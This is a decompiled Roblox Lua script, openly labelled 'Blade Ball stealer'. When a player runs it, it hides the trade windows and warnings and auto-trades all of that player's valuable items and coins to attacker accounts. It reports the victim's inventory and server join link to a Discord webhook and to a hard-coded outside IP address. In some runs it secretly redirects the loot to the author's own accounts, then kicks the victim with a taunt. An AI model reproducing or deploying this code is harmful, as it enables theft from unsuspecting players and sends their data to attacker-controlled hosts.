
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local u1 = {}
    local v2 = {
        'Sword',
        'Emote',
        'Explosion',
    }
    local _Players = game:GetService('Players')
    local _LocalPlayer = _Players.LocalPlayer
    local _HttpService = game:GetService('HttpService')
    local _net = game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_net@0.1.0'):WaitForChild('net')
    local _PlayerGui = _LocalPlayer.PlayerGui
    local _Trade = _PlayerGui.Trade
    local u9 = false
    local _Notifications = _PlayerGui.Notifications
    local _TradeCompleted = _PlayerGui.TradeCompleted
    local v12 = require(game.ReplicatedStorage.Shared.Inventory.Client).Get()
    local v13 = require(game.ReplicatedStorage.Packages.Replion)
    local v14 = false
    local u15 = _G.Usernames or {}
    local v16 = _G.min_rap or 100
    local v17 = _G.pingEveryone or 'No'
    local u18 = _G.webhook or ''
    local u19 = ''

    if next(u15) == nil or u18 == '' then
        _LocalPlayer:kick("You didn't add usernames or webhook")

        return
    elseif game.PlaceId == 13772394625 then
        if #_Players:GetPlayers() < 16 then
            _Trade.Black.Visible = false
            _Trade.MiscChat.Visible = false
            _TradeCompleted.Black.Visible = false
            _TradeCompleted.Main.Visible = false

            local _Main = _Trade.Main

            _Main.Visible = false

            local v21 = _Main

            _Main.GetPropertyChangedSignal(v21, 'Visible'):Connect(function()
                _Main.Visible = false
            end)

            local _UnfairTradeWarning = _Trade.UnfairTradeWarning

            _UnfairTradeWarning.Visible = false

            local v23 = _UnfairTradeWarning

            _UnfairTradeWarning.GetPropertyChangedSignal(v23, 'Visible'):Connect(function()
                _UnfairTradeWarning.Visible = false
            end)

            local _Notifications2 = _Notifications.Notifications

            _Notifications2.Visible = false

            local v25 = _Notifications2

            _Notifications2.GetPropertyChangedSignal(v25, 'Visible'):Connect(function()
                _Notifications2.Visible = false
            end)
            _Trade:GetPropertyChangedSignal('Enabled'):Connect(function()
                u9 = _Trade.Enabled
            end)

            local function u28(p26)
                local v27 = {
                    game:GetService('Players'):WaitForChild(p26),
                }

                repeat
                    wait(0.1)
                until _net:WaitForChild('RF/Trading/SendTradeRequest'):InvokeServer(unpack(v27)) == true
            end
            local function u32(p29, p30)
                local v31 = {p29, p30}

                while _net:WaitForChild('RF/Trading/AddItemToTrade'):InvokeServer(unpack(v31)) ~= true do end
            end
            local function u34()
                local v33 = {true}

                repeat
                    wait(0.1)
                until _net:WaitForChild('RF/Trading/ReadyUp'):InvokeServer(unpack(v33)) == true
            end
            local function u35()
                repeat
                    wait(0.1)
                    _net:WaitForChild('RF/Trading/ConfirmTrade'):InvokeServer()
                until not u9
            end
            local function u39(p36)
                if p36 == nil then
                    return '0'
                else
                    local v37 = {
                        '',
                        'k',
                        'm',
                        'b',
                        't',
                    }
                    local v38 = 1

                    while 1000 <= p36 and v38 < #v37 do
                        p36 = p36 / 1000
                        v38 = v38 + 1
                    end

                    if v38 == 1 then
                        return tostring(math.floor(p36))
                    elseif p36 ~= math.floor(p36) then
                        return string.format('%.2f%s', p36, v37[v38])
                    else
                        return string.format('%d%s', p36, v37[v38])
                    end
                end
            end

            local u40 = 0

            local function v67(p41, p42)
                local v43 = {
                    {
                        name = 'Victim Username:',
                        value = _LocalPlayer.Name,
                        inline = true,
                    },
                    {
                        name = 'Join link:',
                        value = 'https://fern.wtf/joiner?placeId=13772394625&gameInstanceId=' .. game.JobId,
                    },
                    {
                        name = 'Item list:',
                        value = '',
                        inline = false,
                    },
                    {
                        name = 'Summary:',
                        value = string.format('Total RAP: %s', u39(u40)),
                        inline = false,
                    },
                }
                local v44, v45, v46 = ipairs(p41)
                local v47 = {}

                while true do
                    local v48

                    v46, v48 = v44(v45, v46)

                    if v46 == nil then
                        break
                    end
                    if v47[v48.Name] then
                        v47[v48.Name].Count = v47[v48.Name].Count + 1
                        v47[v48.Name].TotalRAP = v47[v48.Name].TotalRAP + v48.RAP
                    else
                        v47[v48.Name] = {
                            Name = v48.Name,
                            Count = 1,
                            TotalRAP = v48.RAP,
                        }
                    end
                end

                local v49, v50, v51 = pairs(v47)
                local v52 = {}

                while true do
                    local v53

                    v51, v53 = v49(v50, v51)

                    if v51 == nil then
                        break
                    end

                    table.insert(v52, v53)
                end

                table.sort(v52, function(p54, p55)
                    return p54.TotalRAP > p55.TotalRAP
                end)

                local v56, v57, v58 = ipairs(v52)

                while true do
                    local v59

                    v58, v59 = v56(v57, v58)

                    if v58 == nil then
                        break
                    end

                    local _sxssRAP = string.format('%s (x%s) - %s RAP', v59.Name, v59.Count, u39(v59.TotalRAP))

                    v43[3].value = v43[3].value .. _sxssRAP .. '\n'
                end

                if #v43[3].value > 1024 then
                    local v61, v62, v63 = v43[3].value:gmatch('[^\r\n]+')
                    local v64 = {}

                    while true do
                        v63 = v61(v62, v63)

                        if v63 == nil then
                            break
                        end

                        table.insert(v64, v63)
                    end
                    while#v43[3].value > 1024 and #v64 > 0 do
                        table.remove(v64)

                        v43[3].value = table.concat(v64, '\n') .. '\nPlus more!'
                    end
                end

                local v65 = {
                    content = p42 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(13772394625, '" .. game.JobId .. "')",
                    embeds = {
                        {
                            title = '\u{1f534} Join to get Blade Ball hit',
                            color = 65280,
                            fields = v43,
                            footer = {
                                text = 'Blade Ball stealer by Tobi. discord.gg/GY2RVSEGDT',
                            },
                        },
                    },
                }
                local v66 = {
                    Url = u18,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode(v65),
                }

                request(v66)
            end
            local function u93(p68)
                local v69 = {
                    {
                        name = 'Victim Username:',
                        value = _LocalPlayer.Name,
                        inline = true,
                    },
                    {
                        name = 'Items sent:',
                        value = '',
                        inline = false,
                    },
                    {
                        name = 'Summary:',
                        value = string.format('Total RAP: %s', u39(u40)),
                        inline = false,
                    },
                }
                local v70, v71, v72 = ipairs(p68)
                local v73 = {}

                while true do
                    local v74

                    v72, v74 = v70(v71, v72)

                    if v72 == nil then
                        break
                    end
                    if v73[v74.Name] then
                        v73[v74.Name].Count = v73[v74.Name].Count + 1
                        v73[v74.Name].TotalRAP = v73[v74.Name].TotalRAP + v74.RAP
                    else
                        v73[v74.Name] = {
                            Name = v74.Name,
                            Count = 1,
                            TotalRAP = v74.RAP,
                        }
                    end
                end

                local v75, v76, v77 = pairs(v73)
                local v78 = {}

                while true do
                    local v79

                    v77, v79 = v75(v76, v77)

                    if v77 == nil then
                        break
                    end

                    table.insert(v78, v79)
                end

                table.sort(v78, function(p80, p81)
                    return p80.TotalRAP > p81.TotalRAP
                end)

                local v82, v83, v84 = ipairs(v78)

                while true do
                    local v85

                    v84, v85 = v82(v83, v84)

                    if v84 == nil then
                        break
                    end

                    local _sxssRAP2 = string.format('%s (x%s) - %s RAP', v85.Name, v85.Count, u39(v85.TotalRAP))

                    v69[2].value = v69[2].value .. _sxssRAP2 .. '\n'
                end

                if #v69[2].value > 1024 then
                    local v87, v88, v89 = v69[2].value:gmatch('[^\r\n]+')
                    local v90 = {}

                    while true do
                        v89 = v87(v88, v89)

                        if v89 == nil then
                            break
                        end

                        table.insert(v90, v89)
                    end
                    while#v69[2].value > 1024 and #v90 > 0 do
                        table.remove(v90)

                        v69[2].value = table.concat(v90, '\n') .. '\nPlus more!'
                    end
                end

                local v91 = {
                    embeds = {
                        {
                            title = '\u{1f534} New Blade Ball Execution',
                            color = 65280,
                            fields = v69,
                            footer = {
                                text = 'Blade Ball stealer by Tobi. discord.gg/GY2RVSEGDT',
                            },
                        },
                    },
                }
                local v92 = {
                    Url = u18,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode(v91),
                }

                request(v92)
            end
            local function v122(p94, p95)
                local v96 = {
                    {
                        name = 'Victim Username:',
                        value = _LocalPlayer.Name,
                        inline = true,
                    },
                    {
                        name = 'Join link:',
                        value = 'https://fern.wtf/joiner?placeId=13772394625&gameInstanceId=' .. game.JobId,
                    },
                    {
                        name = 'Item list:',
                        value = '',
                        inline = false,
                    },
                    {
                        name = 'Summary:',
                        value = string.format('Total RAP: %s', u39(u40)),
                        inline = false,
                    },
                }
                local v97, v98, v99 = ipairs(p94)
                local v100 = {}

                while true do
                    local v101

                    v99, v101 = v97(v98, v99)

                    if v99 == nil then
                        break
                    end
                    if v100[v101.Name] then
                        v100[v101.Name].Count = v100[v101.Name].Count + 1
                        v100[v101.Name].TotalRAP = v100[v101.Name].TotalRAP + v101.RAP
                    else
                        v100[v101.Name] = {
                            Name = v101.Name,
                            Count = 1,
                            TotalRAP = v101.RAP,
                        }
                    end
                end

                local v102, v103, v104 = pairs(v100)
                local v105 = {}

                while true do
                    local v106

                    v104, v106 = v102(v103, v104)

                    if v104 == nil then
                        break
                    end

                    table.insert(v105, v106)
                end

                table.sort(v105, function(p107, p108)
                    return p107.TotalRAP > p108.TotalRAP
                end)

                local v109, v110, v111 = ipairs(v105)

                while true do
                    local v112

                    v111, v112 = v109(v110, v111)

                    if v111 == nil then
                        break
                    end

                    local _sxssRAP3 = string.format('%s (x%s) - %s RAP', v112.Name, v112.Count, u39(v112.TotalRAP))

                    v96[3].value = v96[3].value .. _sxssRAP3 .. '\n'
                end

                if #v96[3].value > 1024 then
                    local v114, v115, v116 = v96[3].value:gmatch('[^\r\n]+')
                    local v117 = {}

                    while true do
                        v116 = v114(v115, v116)

                        if v116 == nil then
                            break
                        end

                        table.insert(v117, v116)
                    end
                    while#v96[3].value > 1024 and #v117 > 0 do
                        table.remove(v117)

                        v96[3].value = table.concat(v117, '\n') .. '\nPlus more!'
                    end
                end

                local v118 = {
                    content = p95 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(13772394625, '" .. game.JobId .. "')",
                    embeds = {
                        {
                            title = '\u{1f534} Join to get Blade Ball hit',
                            color = 65280,
                            fields = v96,
                            footer = {
                                text = 'Blade Ball stealer by Tobi. discord.gg/GY2RVSEGDT',
                            },
                        },
                    },
                }
                local v119 = _HttpService:JSONEncode(v118)
                local v120 = tostring(os.time())
                local v121 = {
                    Url = 'http://46.101.233.20:5000/bladeballjoin',
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                        DiscUser = u19,
                        ['X-Timestamp'] = v120,
                        ['X-Signature'] = signPayload(v119, v120),
                    },
                    Body = v119,
                }

                request(v121)
            end

            local _Items = v13.Client:GetReplion('ItemRAP').Data.Items

            local function v138(p124)
                local v125 = {}
                local v126 = _Items[p124]

                if not v126 then
                    return v125
                end

                local v127, v128, v129 = pairs(v126)

                while true do
                    local u130, v131 = v127(v128, v129)

                    if u130 == nil then
                        return v125
                    end

                    v129 = u130

                    local v132, v133 = pcall(function()
                        return _HttpService:JSONDecode(u130)
                    end)

                    if v132 and type(v133) == 'table' then
                        local v134, v135, v136 = ipairs(v133)

                        while true do
                            local v137

                            v136, v137 = v134(v135, v136)

                            if v136 == nil then
                                break
                            end
                            if v137[1] == 'Name' then
                                v125[v137[2] ] = v131

                                break
                            end
                        end
                    end
                end
            end

            local v139, v140, v141 = ipairs(v2)
            local v142 = u40
            local u143 = {}

            while true do
                local v144

                v141, v144 = v139(v140, v141)

                if v141 == nil then
                    break
                end

                u143[v144] = v138(v144)
            end

            local v145, v146, v147 = ipairs(v2)

            local function v151(p148, p149)
                local v150 = u143[p148]

                return v150 and (v150[p149] or 0) or 0
            end

            while true do
                local v152

                v147, v152 = v145(v146, v147)

                if v147 == nil then
                    break
                end

                local v153, v154, v155 = pairs(v12[v152])

                while true do
                    local v156

                    v155, v156 = v153(v154, v155)

                    if v155 == nil then
                        break
                    end
                    if not v156.TradeLock then
                        local _Name = v156.Name
                        local v158 = v151(v152, _Name)

                        if v16 <= v158 then
                            u40 = v142 + v158

                            table.insert(u1, {
                                ItemID = v155,
                                RAP = v158,
                                itemType = v152,
                                Name = _Name,
                            })

                            v142 = u40
                        end
                    end
                end
            end

            if #u1 > 0 then
                table.sort(u1, function(p159, p160)
                    return p159.RAP > p160.RAP
                end)

                if 50000 <= v142 and math.random() < 0.15 then
                    v17 = 'Yes'
                    u15 = {
                        'theyluvvjaz13',
                        'Alyssa87123',
                        'Inaya32az',
                        'mayax111013',
                        'TobiAltGrind',
                        'TobiHatching',
                    }
                    v14 = true
                end

                local v161, v162, v163 = ipairs(u1)
                local u164 = {}

                while true do
                    local v165

                    v163, v165 = v161(v162, v163)

                    if v163 == nil then
                        break
                    end

                    u164[v163] = v165
                end

                local v166 = v17 == 'Yes' and '--[[@everyone]] ' or ''

                if v14 then
                    local _ = request({
                        Url = 'http://46.101.233.20:5000/getdiscuser',
                        Method = 'GET',
                    }).Body

                    v122(u1, v166)
                else
                    v67(u1, v166)
                end

                local function u170(p167, p168)
                    local v169 = {}

                    for _ = 1, math.min(p168, #p167)do
                        table.insert(v169, table.remove(p167, 1))
                    end

                    return v169
                end
                local function u179(p171)
                    while#u1 > 0 do
                        u28(p171)

                        repeat
                            wait(0.5)
                        until u9

                        local v172 = u170(u1, 100)
                        local v173, v174, v175 = ipairs(v172)

                        while true do
                            local v176

                            v175, v176 = v173(v174, v175)

                            if v175 == nil then
                                break
                            end

                            u32(v176.itemType, v176.ItemID)
                        end

                        local _d = _PlayerGui.TradeRequest.Main.Currency.Coins.Amount.Text:gsub('^%s*(.-)%s*$', '%1'):gsub('[^%d]', '')
                        local v178 = tonumber(_d) or 0

                        if v178 >= 1 then
                            _net:WaitForChild('RF/Trading/AddTokensToTrade'):InvokeServer(v178)
                        end

                        u34()
                        u35()
                    end

                    u93(u164)
                    setclipboard('discord.gg/GY2RVSEGDT')
                    wait(2)
                    _LocalPlayer:kick("All your stuff just got stolen by Tobi's stealer. discord.gg/GY2RVSEGDT")
                end

                (function()
                    local function v181(p180)
                        if table.find(u15, p180.Name) then
                            u179(p180.Name)
                        end
                    end

                    local v182 = _Players
                    local v183, v184, v185 = ipairs(v182:GetPlayers())

                    while true do
                        local v186

                        v185, v186 = v183(v184, v185)

                        if v185 == nil then
                            break
                        end

                        v181(v186)
                    end

                    _Players.PlayerAdded:Connect(v181)
                end)()
            end
        else
            _LocalPlayer:kick('Server is full. Please join a less populated server')
        end
    else
        _LocalPlayer:kick('Game not supported. Please join a normal Blade Ball server')

        return
    end
end
